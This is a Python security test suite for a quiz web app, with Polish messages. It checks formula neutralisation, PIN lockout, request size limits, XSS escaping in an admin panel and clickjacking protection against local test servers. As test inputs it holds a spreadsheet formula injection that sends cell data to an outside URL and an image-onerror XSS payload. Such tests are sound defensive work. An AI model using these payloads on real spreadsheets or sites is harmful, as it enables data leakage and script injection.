# Testy zabezpieczeń QUOZ (warstwa QSEC i neutralizacja HTML).
#   node tests/server.js 8787
#   GS=matura/apps_script.gs FIX=tests/matura_fixture.json node tests/server.js 8791
#   python3 tests/e2e_security.py [http://localhost:8787] [http://localhost:8791]
import json, sys, urllib.request, urllib.parse
from playwright.sync_api import sync_playwright

V2 = sys.argv[1] if len(sys.argv) > 1 else 'http://localhost:8787'
MAT = sys.argv[2] if len(sys.argv) > 2 else 'http://localhost:8791'
fails = 0
def ok(cond, msg):
    global fails
    print(('ok  ' if cond else 'FAIL'), msg)
    if not cond: fails += 1
def post(base, o, raw=None):
    r = urllib.request.Request(base + '/exec', data=raw if raw is not None else json.dumps(o).encode(), method='POST')
    return json.loads(urllib.request.urlopen(r).read())
def get(base, path): return json.loads(urllib.request.urlopen(base + path).read())
def sheet(base, n): return get(base, '/__sheet?n=' + urllib.parse.quote(n))

# --- 1. formuły w danych uczestnika zapisują się jako tekst ---
get(V2, '/__reset')
evil = '=IMPORTDATA("https://example.com/?"&A1)'
r = post(V2, {'type': 'join', 'name': evil[:20], 'tok': 'sec1'})
cells = [c for row in (sheet(V2, 'Pseudonimy') or []) for c in row if isinstance(c, str) and 'IMPORTDATA' in c]
ok(r.get('ok') == 1 and cells and all(c.startswith("'") for c in cells), 'pseudonim zaczynający się od „=” trafia do arkusza jako tekst')
cells = [c for row in (sheet(V2, 'Odpowiedzi live') or []) for c in row if isinstance(c, str) and 'IMPORTDATA' in c]
ok(cells and all(c.startswith("'") for c in cells), 'to samo w karcie Odpowiedzi live')
r = post(V2, {'type': 'join', 'name': '-12,5', 'tok': 'sec2'})
ok(any('-12,5' in row for row in sheet(V2, 'Pseudonimy')), 'liczby z minusem zostają bez zmian')

# --- 2. komendy ekranu TV: blokada po 10 błędnych PIN-ach ---
get(V2, '/__reset')
for i in range(10): post(V2, {'type': 'host', 'cmd': 'reset', 'pin': '0000%02d' % i})
r = post(V2, {'type': 'host', 'cmd': 'reset', 'pin': '1213'})
ok(r.get('ok') == 0 and 'Zbyt wiele' in str(r.get('error')), 'po 10 błędnych PIN-ach także poprawny PIN jest odrzucany przez 10 minut')
r = post(V2, {'type': 'admin', 'op': 'load', 'pin': '1213'})
ok(r.get('ok') == 0, 'blokada obejmuje też panel #admin')
get(V2, '/__reset')
r = post(V2, {'type': 'host', 'cmd': 'pnext', 'pin': 'zly'})
ok(r.get('ok') == 0 and r.get('error') == 'pin', 'komendy głosowań (pHost) wymagają PIN-u')

# --- 3. pusty PIN w Sterowaniu zamyka panel ---
get(V2, '/__set?label=' + urllib.parse.quote('PIN prowadzącego') + '&value=')
r = post(V2, {'type': 'host', 'cmd': 'reset', 'pin': ''})
ok(r.get('ok') == 0, 'pusty PIN nie otwiera komend ekranu TV')
r = post(V2, {'type': 'admin', 'op': 'load', 'pin': ''})
ok(r.get('ok') == 0, 'pusty PIN nie otwiera panelu')
get(V2, '/__reset')

# --- 4. bramka: zbyt duże żądanie ---
r = post(V2, None, raw=json.dumps({'type': 'join', 'name': 'x', 'tok': 'x', 'pad': 'a' * 300000}).encode())
ok(r.get('ok') == 0 and 'zbyt duże' in r.get('error', ''), 'żądanie powyżej 250 kB odrzucone')
r = post(V2, {'type': 'admin', 'op': 'load', 'pin': '1213'})
ok(r.get('ok') == 1 and r.get('weakPin') is True, 'panel ostrzega przed krótkim PIN-em (dane testowe: 1213)')

# --- 5. Q Matura: notatka ucznia nie wykonuje kodu w panelu prowadzącego ---
get(MAT, '/__reset')
xss = '<img src=x onerror="window.__pwn=1">'
r = post(MAT, {'type': 'sync', 'code': 'ABC234', 'items': [{'k': 'feel', 'uid': 'x1', 'id': 'PP-2026-05-4', 'f': 'talk', 'r': [], 'note': xss, 'p': 0, 'pkt': 1}]})
ok(r.get('ok') == 1, 'zgłoszenie z podejrzaną notatką zapisane')
with sync_playwright() as p:
    b = p.chromium.launch(); pg = b.new_page(viewport={'width': 1200, 'height': 900})
    errs = []; pg.on('pageerror', lambda e: errs.append(str(e)))
    pg.route('https://cdn.jsdelivr.net/**', lambda rt: rt.abort())
    pg.goto(MAT + '/matura/#admin'); pg.wait_for_selector('#pin'); pg.fill('#pin', '1213'); pg.click('#go')
    pg.wait_for_selector('[data-c="ABC-234"]'); pg.click('[data-c="ABC-234"]'); pg.wait_for_selector('#disc'); pg.wait_for_timeout(600)
    ok(pg.evaluate('window.__pwn') is None, 'kod z notatki nie został wykonany')
    ok('<img src=x' in pg.inner_text('main'), 'notatka widoczna jako zwykły tekst')
    ok(not errs, 'brak błędów JavaScript: ' + '; '.join(errs))
    # --- 6. panel nie daje się osadzić w ramce (clickjacking) ---
    pg.set_content('<iframe id="f" src="%s/v2/#admin" width="600" height="400"></iframe>' % V2)
    pg.wait_for_timeout(2500)
    fr = [f for f in pg.frames if '/v2/' in f.url]
    hidden = fr and fr[0].evaluate("document.documentElement.style.display") == 'none'
    ok(V2 + '/v2/' in pg.url or hidden, 'panel osadzony w cudzej ramce jest ukryty (przeglądarka blokuje też przejście)')
    pg.goto(V2 + '/v2/'); pg.wait_for_timeout(500)
    ok(pg.evaluate("document.documentElement.style.display") != 'none', 'strona uczestnika otwarta normalnie nie jest ukryta')
    b.close()

print('\nTesty zabezpieczeń: ' + ('wszystkie zaliczone' if not fails else '%d błędów' % fails))
sys.exit(1 if fails else 0)
